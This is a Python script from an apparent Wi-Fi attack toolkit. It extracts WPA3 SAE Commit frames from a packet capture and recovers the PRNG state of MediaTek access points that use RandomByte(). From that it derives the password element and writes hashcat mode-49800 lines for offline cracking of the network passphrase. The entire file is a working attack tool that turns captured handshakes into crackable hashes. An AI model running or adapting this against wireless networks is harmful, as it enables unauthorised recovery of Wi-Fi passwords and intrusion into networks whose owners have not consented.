"""Needs hashcat mode 49800 (https://github.com/hashcat/hashcat/pull/5215). hashcat v8.1.0 and older don't have it.

Write a hashcat line for each PWE derived from an AP's SAE Commit in a pcap, to the pcap's .hc49800.
The state search recovers the PWE only when the AP's PRNG is MediaTek's RandomByte() (SAEnguine).
The SSID comes from the capture's own beacons.

Run from the wifit3 directory. Details: scripts/sae/README.md"""
import argparse
import io
import sys
from pathlib import Path

from wifit3.crack.sae_recovery import store_recovered_state
from wifit3.crack.state_search import recover_state
from wifit3.dot11.mac import mac_to_str
from wifit3.dot11.packet import AuthPacket
from wifit3.dot11.parser import WlanFrameParser
from wifit3.dot11.sae import SaeGroup, SaeCommitStatus, parse_sae_commit, sae_commit_group
from wifit3.persist.pcap import read_access_points, read_pcap
from wifit3.persist.sae_capture import SaeCapture, hc49800_line


def main() -> None:
    if isinstance(sys.stdout, io.TextIOWrapper):
        sys.stdout.reconfigure(errors="backslashreplace")   # a Windows pipe is cp1252; an SSID may not be
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("pcap")
    parser.add_argument("--bssid", help="only this AP's commits")
    args = parser.parse_args()
    print("[!] Needs hashcat mode 49800 (https://github.com/hashcat/hashcat/pull/5215)."
          " hashcat v8.1.0 and older don't have it.")

    path = Path(args.pcap)
    if not path.is_file():
        sys.exit(f"[-] {path}: not found, or not a file")
    frames = list(read_pcap(path))
    if not frames:
        sys.exit(f"[-] {path.name}: not a pcap or pcapng of 802.11 frames (raw, radiotap or Prism)")
    access_points = {ap.bssid: ap for ap in read_access_points(path.name, frames)}
    if not access_points:
        sys.exit(f"[-] {path.name}: no beacons, so no SSID for the hashcat line")
    wanted = None
    if args.bssid:
        wanted = args.bssid.lower().replace("-", ":")
        if wanted not in access_points:
            sys.exit(f"[-] {path.name}: no beacon from {args.bssid} (write it as aa:bb:cc:dd:ee:ff)")
    hashcat_path = path.with_suffix(".hc49800")
    written_lines: set[str] = set()
    if hashcat_path.exists():
        try:
            written_lines = set(hashcat_path.read_text(encoding="utf-8").splitlines())
        except (OSError, UnicodeDecodeError) as error:
            sys.exit(f"[-] cannot read {hashcat_path}: {error}")

    authentication_frames = 0
    sae_commits = 0
    hash_to_element_commits = 0
    hunting_and_pecking_commits = 0
    derived_pwes = 0
    lines_written = 0
    searched_scalars: set[int] = set()
    other_group_bssids: set[str] = set()
    for raw, timestamp in frames:
        packet = WlanFrameParser.parse_80211_frame(raw, 0)
        if not isinstance(packet, AuthPacket):
            continue
        ap = access_points.get(packet.source)
        if ap is None or (wanted is not None and packet.source != wanted):
            continue                      # a station's frame, or another AP's
        ap_name = f"{ap.ssid or '(hidden SSID)'} {ap.bssid}"
        authentication_frames += 1
        group = sae_commit_group(packet)
        if group is not None and group != SaeGroup.P256:
            if ap.bssid not in other_group_bssids:
                other_group_bssids.add(ap.bssid)
                print(f"[-] {ap_name}: group {group} SAE Commit, only group 19 (P-256) is supported")
            continue
        commit = parse_sae_commit(packet)
        if commit is None:
            continue
        if commit.scalar in searched_scalars:
            continue                      # a retransmission
        searched_scalars.add(commit.scalar)
        sae_commits += 1
        if commit.method != SaeCommitStatus.HUNT_AND_PECK:
            hash_to_element_commits += 1
            print(f"[-] {ap_name}: hash-to-element (H2E) Commit, not supported")
            continue
        hunting_and_pecking_commits += 1
        capture = SaeCapture(
            bssid=ap.bssid, ssid=ap.ssid, ssid_bytes=ap.ssid_bytes,
            client_mac=mac_to_str(commit.receiver),
            method=commit.method, group=commit.group, captured_at=int(timestamp),
            scalar=commit.scalar, element_x=commit.element_x, element_y=commit.element_y)
        state = recover_state(commit.scalar)
        if state is None or not store_recovered_state(capture, state):
            print(f"[-] {ap_name}: PRNG is not RandomByte(), no PWE")
            continue
        derived_pwes += 1
        hashcat_line = hc49800_line(capture)
        if hashcat_line is None:
            print(f"[-] {ap_name}: hidden SSID that nothing in the pcap reveals; the hashcat line needs it")
            continue
        if hashcat_line in written_lines:
            print(f"[=] already in {hashcat_path.name}: {hashcat_line}")
            continue
        try:
            with hashcat_path.open("a", encoding="utf-8", newline="\n") as hashcat_file:
                hashcat_file.write(hashcat_line + "\n")
        except OSError as error:
            sys.exit(f"[-] cannot write {hashcat_path}: {error}")
        written_lines.add(hashcat_line)
        lines_written += 1
        print(f"[+] {hashcat_line}")

    print(f"Authentication frames from APs:  {authentication_frames:>4}")
    print(f"...with group-19 SAE Commits:    {sae_commits:>4}")
    print(f"...hash-to-element (H2E):        {hash_to_element_commits:>4}  (not supported)")
    print(f"...hunting-and-pecking (H&P):    {hunting_and_pecking_commits:>4}")
    print(f"...and RandomByte() PRNG:        {derived_pwes:>4}")
    print(f"\n{lines_written} .hc49800 lines written")


if __name__ == "__main__":
    main()
